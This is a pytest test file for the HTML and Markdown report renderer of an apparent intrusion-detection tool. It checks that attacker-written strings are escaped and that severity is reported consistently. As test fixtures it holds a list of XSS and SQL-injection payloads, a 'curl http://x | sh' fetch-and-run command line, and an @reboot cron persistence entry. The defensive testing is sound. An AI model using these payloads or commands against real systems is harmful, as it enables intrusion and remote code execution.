"""
Report rendering.

A report is the only artefact in this system that gets forwarded by email,
opened in a browser and printed to PDF by people who are not expecting it to
be hostile — and almost every string in it was written by an attacker on a
monitored server. Process names, command lines, file paths, cron contents and
account names are all attacker-chosen.

So the first half of this file is escaping, from several directions, and it is
the half that matters. The second half checks that the two audiences say the
same thing about severity, because a client report that softened a critical
finding would be worse than no report at all.
"""
from __future__ import annotations

from datetime import datetime, timezone
from html.parser import HTMLParser

import pytest

from app.reports import build, render_html, render_markdown

# Payloads that each break a different naive approach to building HTML.
HOSTILE = [
    "<script>alert(1)</script>",
    '"><script>alert(2)</script>',
    "<img src=x onerror=alert(3)>",
    "javascript:alert(4)",
    "</title><script>alert(5)</script>",
    "<style>body{display:none}</style>",
    "<iframe src=//evil.invalid></iframe>",
    "'; DROP TABLE events; --",
    "<svg/onload=alert(6)>",
]


def _incident(**over):
    base = {
        "id": "11111111-1111-1111-1111-111111111111",
        "title": "Suspicious process: zsvc",
        "hostname": "tenggirivm-c",
        "trust": "trusted",
        "severity": "critical",
        "triage_score": 80,
        "os_family": "rhel",
        "os_version": "AlmaLinux 9",
        "opened_at": datetime(2026, 9, 15, 6, 27, tzinfo=timezone.utc),
        "triage_reasons": [
            {"code": "exe_deleted", "weight": 60,
             "detail": "binary unlinked while still running: ./zsvc"},
            {"code": "relative_path_exec", "weight": 20,
             "detail": "launched by relative path: ./zsvc"},
        ],
    }
    base.update(over)
    return base


def _events(**over):
    return [{
        "id": 1,
        "event_type": "process_started",
        "observed_at": datetime(2026, 9, 15, 6, 27, tzinfo=timezone.utc),
        "subject": over.get("subject", "zsvc"),
        "payload": over.get("payload", {"cmdline": "./zsvc", "exe_path": "/home/a/zsvc"}),
    }]


def _analysis(**over):
    base = {
        "id": "22222222-2222-2222-2222-222222222222",
        "model": "claude-x", "prompt_version": "1", "error": None,
        "error_kind": None, "attempts": 1, "verdict": "malicious",
        "confidence": 0.92, "malware_family": "generic-linux-miner",
        "summary": "A cryptominer is running as the hosting account.",
        "reasoning": "The binary was unlinked while running.",
        "indicators": ["/home/a/zsvc"], "likely_persistence": ["cron entry"],
        "recommended_actions": [
            {"action_id": "list_processes", "params": {}, "rationale": "enumerate"}
        ],
        "needs_human_review": True, "kb_matches": [{"name": "zsvc cryptominer"}],
        "tokens": [100, 50],
    }
    base.update(over)
    return base


# ---------------------------------------------------------------------------
# escaping
# ---------------------------------------------------------------------------


class _Inspector(HTMLParser):
    """
    Parses the rendered document the way a browser would.

    Substring matching is the wrong tool here and gives both false alarms and
    false comfort: `&lt;img src=x onerror=alert(1)&gt;` contains the text
    "onerror=" and is completely inert, while a cleverly split payload
    contains no such substring and is not. What matters is the element and
    attribute structure the parser actually produces.
    """

    DANGEROUS_TAGS = {
        "script", "iframe", "object", "embed", "svg", "applet", "base",
        "form", "link", "meta-refresh",
    }

    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.tags: list[str] = []
        self.event_handlers: list[tuple[str, str]] = []
        self.uri_attrs: list[tuple[str, str]] = []
        self.text: list[str] = []

    def handle_starttag(self, tag, attrs):
        self.tags.append(tag)
        for name, value in attrs:
            name = (name or "").lower()
            value = (value or "")
            if name.startswith("on"):
                self.event_handlers.append((tag, name))
            if name in ("href", "src", "action", "formaction", "data"):
                self.uri_attrs.append((name, value))

    def handle_data(self, data):
        self.text.append(data)

    @property
    def body_text(self) -> str:
        return "".join(self.text)


def _inspect(html: str) -> _Inspector:
    p = _Inspector()
    p.feed(html)
    return p


@pytest.mark.parametrize("payload", HOSTILE)
@pytest.mark.parametrize("audience", ["engineer", "client"])
def test_hostile_strings_never_become_markup(payload, audience):
    """
    The attacker controls the process name, the command line and the path.
    Every one of them lands in the report, and none may become an element.
    """
    incident = _incident(
        title=payload,
        hostname=payload,
        triage_reasons=[{"code": "exe_deleted", "weight": 60, "detail": payload}],
    )
    events = _events(subject=payload, payload={"cmdline": payload, "exe_path": payload})
    html = render_html(build(incident, events, _analysis(summary=payload), audience))
    doc = _inspect(html)

    assert not (set(doc.tags) & _Inspector.DANGEROUS_TAGS), (
        f"{payload!r} produced elements: "
        f"{sorted(set(doc.tags) & _Inspector.DANGEROUS_TAGS)}"
    )
    assert not doc.event_handlers, f"event handler attributes: {doc.event_handlers}"
    assert not [v for _, v in doc.uri_attrs if v.lower().startswith("javascript:")]

    # It must survive as readable text. A report that silently dropped hostile
    # input would hide the very evidence it exists to show.
    assert payload in doc.body_text, "the payload was dropped rather than escaped"


def test_hostile_analysis_fields_never_become_markup():
    """
    The model's output is attacker-influenced too: it reasons over text the
    attacker wrote and can be steered into repeating it back.
    """
    analysis = _analysis(
        summary="<script>alert('summary')</script>",
        reasoning="<img src=x onerror=alert(1)>",
        indicators=["<script>alert('ioc')</script>"],
        likely_persistence=["<iframe src=//evil.invalid>"],
        recommended_actions=[{
            "action_id": "<script>x</script>",
            "params": {"p": "<script>y</script>"},
            "rationale": "<a href=javascript:alert(1)>z</a>",
        }],
        malware_family="<svg/onload=alert(2)>",
    )
    doc = _inspect(render_html(build(_incident(), _events(), analysis, "engineer")))

    assert not (set(doc.tags) & _Inspector.DANGEROUS_TAGS)
    assert not doc.event_handlers
    assert not [v for _, v in doc.uri_attrs if v.lower().startswith("javascript:")]


def test_the_parser_would_notice_an_unescaped_payload():
    """
    Guards the guard. If esc() were removed, the tests above must fail —
    so prove the inspector actually detects raw markup.
    """
    doc = _inspect("<div><script>alert(1)</script><img src=x onerror=y></div>")
    assert "script" in doc.tags
    assert doc.event_handlers


def test_the_document_contains_no_script_element_at_all():
    """
    Belt and braces: the endpoint also serves this with a CSP forbidding
    script, but the document itself should never need one.
    """
    for audience in ("engineer", "client"):
        html = render_html(build(_incident(), _events(), _analysis(), audience))
        assert "<script" not in html.lower()
        assert "javascript:" not in html.lower()


def test_markdown_keeps_hostile_text_inside_a_code_span():
    """Markdown gets forwarded and pasted into tickets that render it."""
    incident = _incident(
        triage_reasons=[{"code": "exe_deleted", "weight": 60,
                         "detail": "<script>alert(1)</script>"}]
    )
    md = render_markdown(build(incident, _events(), None, "client"))
    assert "`<script>alert(1)</script>`" in md


# ---------------------------------------------------------------------------
# both audiences tell the same truth
# ---------------------------------------------------------------------------


def test_client_report_never_softens_the_severity():
    for audience in ("engineer", "client"):
        html = render_html(build(_incident(severity="critical"), _events(), None, audience))
        assert "Critical" in html


def test_model_disagreement_is_shown_not_applied():
    """
    Design rule 8. If a model calls an active miner benign, a report that
    quietly dropped the disagreement would be the model lowering the severity
    by omission.
    """
    report = build(_incident(severity="critical"), _events(),
                   _analysis(verdict="benign"), "client")
    assert report["disagreement"]
    assert "rule score stands" in report["disagreement"]
    html = render_html(report)
    assert "disagreed" in html.lower()
    assert "Critical" in html


def test_agreement_produces_no_disagreement_notice():
    report = build(_incident(), _events(), _analysis(verdict="malicious"), "engineer")
    assert report["disagreement"] is None


def test_untrusted_host_is_flagged_in_both_audiences():
    for audience in ("engineer", "client"):
        html = render_html(build(_incident(trust="untrusted"), _events(), None, audience))
        assert "untrusted" in html.lower()
        assert "testimony from a suspect" in html


# ---------------------------------------------------------------------------
# no model, no problem
# ---------------------------------------------------------------------------


def test_a_report_renders_with_no_analysis_at_all():
    """
    Reporting must survive the provider outage that coincides with the
    incident. Detection does; so should the document that describes it.
    """
    for audience in ("engineer", "client"):
        html = render_html(build(_incident(), _events(), None, audience))
        assert "Critical" in html
        assert "binary unlinked" in html
        assert "does not depend on a model" in html


def test_a_failed_analysis_says_so_without_hiding_the_findings():
    analysis = _analysis(error="HTTP 429: slow down", error_kind="rate_limit",
                         summary=None, verdict=None)
    html = render_html(build(_incident(), _events(), analysis, "engineer"))
    assert "rate_limit" in html
    assert "binary unlinked" in html


def test_every_signal_the_rules_emit_has_a_plain_language_line():
    """
    A client report with a blank explanation is the failure mode here: the
    reader is told something is wrong and not what. Any new rule must bring
    its narrative with it, and this test is what says so.
    """
    from app.reports import SIGNAL_NARRATIVES
    from app.triage import rules

    emitted = set()
    import inspect
    source = inspect.getsource(rules)
    for line in source.splitlines():
        if "Signal(" in line and '"' in line:
            code = line.split('Signal("', 1)[-1].split('"', 1)[0]
            if code and code.replace("_", "").isalnum():
                emitted.add(code)

    missing = sorted(emitted - set(SIGNAL_NARRATIVES))
    assert not missing, f"signals with no plain-language narrative: {missing}"


# ---------------------------------------------------------------------------
# the attack map, once it is inside a rendered report
# ---------------------------------------------------------------------------


def test_the_timeline_appears_in_both_audiences():
    events = [
        {"id": 1, "event_type": "auth_success",
         "observed_at": datetime(2026, 9, 15, 6, 27, tzinfo=timezone.utc),
         "subject": "deploy",
         "payload": {"username": "deploy", "source_ip": "203.0.113.7"}},
        {"id": 2, "event_type": "process_exec",
         "observed_at": datetime(2026, 9, 15, 6, 27, 4, tzinfo=timezone.utc),
         "subject": "sh",
         "payload": {"comm": "sh", "argv": "sh -c curl http://x | sh",
                     "pid": 100, "username": "deploy"}},
    ]
    for audience in ("engineer", "client"):
        html = render_html(build(_incident(), events, _analysis(), audience))
        assert "What happened, in order" in html, audience
        assert "How much of this was observed" in html, audience


def test_a_short_lived_process_is_labelled_as_already_gone():
    """
    An engineer reads the report, runs `ps`, finds nothing, and concludes the
    tool is wrong. The label is what stops that.
    """
    events = [{
        "id": 1, "event_type": "process_exec",
        "observed_at": datetime(2026, 9, 15, 6, 27, tzinfo=timezone.utc),
        "subject": "kworker",
        "payload": {"comm": "kworker", "argv": "/tmp/.x/kworker", "pid": 9},
    }]
    html = render_html(build(_incident(), events, None, "engineer"))
    assert "already exited" in html
    assert "will not appear in `ps`" in html


@pytest.mark.parametrize("payload", HOSTILE)
def test_hostile_argv_never_becomes_markup_in_the_timeline(payload):
    """
    argv is the single most attacker-controlled string in the system — it is
    literally the command they chose to run — and the timeline prints it
    prominently. This is the field most worth getting wrong.
    """
    events = [{
        "id": 1, "event_type": "process_exec",
        "observed_at": datetime(2026, 9, 15, 6, 27, tzinfo=timezone.utc),
        "subject": payload,
        "payload": {"comm": payload, "argv": payload, "pid": 1,
                    "username": payload},
    }]
    doc = _inspect(render_html(build(_incident(), events, None, "engineer")))

    assert not (set(doc.tags) & _Inspector.DANGEROUS_TAGS)
    assert not doc.event_handlers
    assert not [v for _, v in doc.uri_attrs if v.lower().startswith("javascript:")]
    assert payload in doc.body_text, "the command was dropped rather than escaped"


def test_the_report_states_when_a_link_is_only_circumstantial():
    """
    Design rule: the document must not let a guess read as an observation.
    The wording carries it, not the styling, because this gets pasted into
    emails as plain text.
    """
    events = [
        {"id": 1, "event_type": "auth_success",
         "observed_at": datetime(2026, 9, 15, 6, 27, tzinfo=timezone.utc),
         "subject": "deploy",
         "payload": {"username": "deploy", "source_ip": "203.0.113.7"}},
        {"id": 2, "event_type": "file_changed",
         "observed_at": datetime(2026, 9, 15, 6, 27, 10, tzinfo=timezone.utc),
         "subject": "/var/www/html/x.php",
         "payload": {"username": "deploy", "path": "/var/www/html/x.php"}},
    ]
    html = render_html(build(_incident(), events, None, "client"))
    assert "may be related to" in html
    assert "directly follows" not in html


# ---------------------------------------------------------------------------
# the investigation: what a person found
# ---------------------------------------------------------------------------


def _investigation():
    return [
        {"kind": "attribution", "title": "THC Global Socket (gs-netcat)",
         "detail": "Obfuscated Go build disguised as sshd. Relay-based, opens "
                   "no listening port.",
         "ioc_type": None, "ioc_value": None, "occurred_at": None,
         "author": "poer@example.ac.id",
         "created_at": datetime(2026, 9, 20, 8, 0, tzinfo=timezone.utc)},
        {"kind": "observation", "title": "Reboot persistence via a fake core dump",
         "detail": "@reboot /home/admin/crashed.dump -cron",
         "ioc_type": None, "ioc_value": None, "occurred_at": None,
         "author": "poer@example.ac.id",
         "created_at": datetime(2026, 9, 20, 8, 1, tzinfo=timezone.utc)},
        {"kind": "indicator", "title": "zsvc, recovered from memory",
         "detail": None, "ioc_type": "sha256",
         "ioc_value": "97ecce580ed910688e1ad8a2aec480dc2fe9fd17c746a58dfd23984353824129",
         "occurred_at": None, "author": "poer@example.ac.id",
         "created_at": datetime(2026, 9, 20, 8, 2, tzinfo=timezone.utc)},
        {"kind": "action_taken", "title": "Blocked three relay addresses",
         "detail": "iptables OUTPUT DROP",
         "ioc_type": None, "ioc_value": None,
         "occurred_at": datetime(2026, 9, 20, 8, 30, tzinfo=timezone.utc),
         "author": "poer@example.ac.id",
         "created_at": datetime(2026, 9, 20, 8, 31, tzinfo=timezone.utc)},
    ]


def test_human_findings_reach_both_reports():
    for audience in ("engineer", "client"):
        html = render_html(build(_incident(), _events(), None, audience,
                                 investigation=_investigation()))
        assert "What this was identified as" in html, audience
        assert "What the investigation found" in html, audience
        assert "Indicators of compromise" in html, audience
        assert "What was done about it" in html, audience
        assert "gs-netcat" in html, audience
        assert "97ecce580ed910688e1ad8a2aec480dc2fe9fd17c746a58dfd23984353824129" in html


def test_every_human_finding_names_who_established_it():
    """
    The reports already separate rule output from model output because those
    deserve different amounts of trust. A human conclusion is a third kind,
    and a report that lets "an analyst believes" read as "the kernel
    recorded" is worth less than one that separates them.
    """
    html = render_html(build(_incident(), _events(), None, "engineer",
                             investigation=_investigation()))
    # One attribution line per non-indicator finding (indicators sit in a
    # table with a shared heading).
    assert html.count("Recorded by poer@example.ac.id") >= 3
    assert "not by automated detection" in html


def test_a_report_with_no_investigation_omits_the_section_entirely():
    """An empty heading reads as 'nobody looked', which is a claim."""
    html = render_html(build(_incident(), _events(), None, "engineer"))
    assert "What the investigation found" not in html
    assert "Indicators of compromise" not in html


def test_actions_are_ordered_by_when_they_happened():
    inv = [
        {"kind": "action_taken", "title": "second", "detail": None,
         "ioc_type": None, "ioc_value": None,
         "occurred_at": datetime(2026, 9, 20, 9, 0, tzinfo=timezone.utc),
         "author": "a", "created_at": datetime(2026, 9, 20, 8, 0, tzinfo=timezone.utc)},
        {"kind": "action_taken", "title": "first", "detail": None,
         "ioc_type": None, "ioc_value": None,
         "occurred_at": datetime(2026, 9, 20, 8, 0, tzinfo=timezone.utc),
         "author": "a", "created_at": datetime(2026, 9, 20, 9, 0, tzinfo=timezone.utc)},
    ]
    html = render_html(build(_incident(), _events(), None, "engineer",
                             investigation=inv))
    assert html.index(">first") < html.index(">second")


@pytest.mark.parametrize("payload", HOSTILE)
def test_hostile_human_findings_never_become_markup(payload):
    """
    An analyst pastes the attacker's own path or command line into a note —
    that is the normal way this gets used, and the report is the artefact
    most likely to be opened somewhere unexpected.
    """
    inv = [
        {"kind": "observation", "title": payload, "detail": payload,
         "ioc_type": None, "ioc_value": None, "occurred_at": None,
         "author": payload, "created_at": None},
        {"kind": "indicator", "title": payload, "detail": None,
         "ioc_type": "path", "ioc_value": payload, "occurred_at": None,
         "author": payload, "created_at": None},
    ]
    doc = _inspect(render_html(build(_incident(), _events(), None, "engineer",
                                     investigation=inv)))

    assert not (set(doc.tags) & _Inspector.DANGEROUS_TAGS)
    assert not doc.event_handlers
    assert not [v for _, v in doc.uri_attrs if v.lower().startswith("javascript:")]
    assert payload in doc.body_text, "the note was dropped rather than escaped"


def test_the_client_report_explains_what_an_indicator_is_for():
    """The client is not an engineer and will not know why a hash matters."""
    html = render_html(build(_incident(), _events(), None, "client",
                             investigation=_investigation()))
    assert "search for these on other systems" in html


def test_cygnus_still_states_it_changed_nothing_itself():
    """
    The client report promises Cygnus touched nothing. Human actions now
    appear in the same document, so that promise has to stay unambiguous
    rather than being quietly contradicted two sections earlier.
    """
    html = render_html(build(_incident(), _events(), None, "client",
                             investigation=_investigation()))
    assert "Cygnus itself changed nothing" in html
    assert "has <strong>not</strong> " in html
